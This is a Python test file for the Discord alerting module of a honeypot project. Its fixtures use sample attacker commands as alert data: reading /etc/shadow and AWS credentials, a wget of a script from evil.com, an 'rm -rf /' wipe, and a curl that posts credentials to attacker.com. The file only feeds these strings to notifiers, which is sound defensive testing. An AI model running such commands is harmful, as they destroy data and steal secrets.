"""Tests for the Discord notification system.

These are integration tests that require a configured webhook. They are
skipped automatically when notifications are disabled (no webhook configured).
"""

import pytest

from miragepot.notifications import get_notifier


@pytest.fixture
def notifier():
    n = get_notifier()
    if not n.enabled:
        pytest.skip("notifications disabled (set MIRAGEPOT_NOTIFICATIONS_ENABLED "
                    "and MIRAGEPOT_DISCORD_WEBHOOK_URL to run)")
    return n


@pytest.fixture
def fake_session_log():
    return {
        "session_id": "test_session_12345678",
        "attacker_ip": "192.168.1.100",
        "duration_seconds": 120.5,
        "commands": [
            {"command": "whoami", "threat_score": 10},
            {"command": "cat /etc/shadow", "threat_score": 90},
            {"command": "wget http://evil.com/malware.sh", "threat_score": 95},
        ],
        "ttp_summary": {
            "risk_level": "high",
            "current_stage": "credential_access",
            "techniques_used": [
                {"technique_id": "T1003.008", "description": "/etc/shadow Access"},
                {"technique_id": "T1552.001", "description": "Credentials in Files"},
            ],
        },
        "honeytokens_summary": {
            "unique_tokens_accessed": 2,
            "exfiltration_attempts": 1,
            "token_types_accessed": ["AWS Access Key", "AWS Secret Key"],
            "high_risk": True,
        },
    }


@pytest.mark.integration
def test_session_end_notification(notifier, fake_session_log):
    notifier.send_session_end_summary(fake_session_log)


@pytest.mark.integration
def test_high_threat_command_alert(notifier):
    notifier.send_high_threat_command_alert(
        command="rm -rf / --no-preserve-root",
        threat_score=100,
        session_id="test_session_12345678",
        attacker_ip="192.168.1.100",
    )


@pytest.mark.integration
def test_honeytoken_access_alert(notifier):
    notifier.send_honeytoken_access_alert(
        token_type="AWS Access Key",
        file_path="~/.aws/credentials",
        command="cat ~/.aws/credentials",
        session_id="test_session_12345678",
        attacker_ip="192.168.1.100",
    )


@pytest.mark.integration
def test_exfiltration_alert(notifier):
    notifier.send_exfiltration_alert(
        destination="http://attacker.com:8080",
        tokens=["AWS Access Key", "AWS Secret Key"],
        command="curl -X POST http://attacker.com:8080 -d @/root/.aws/credentials",
        session_id="test_session_12345678",
        attacker_ip="192.168.1.100",
    )
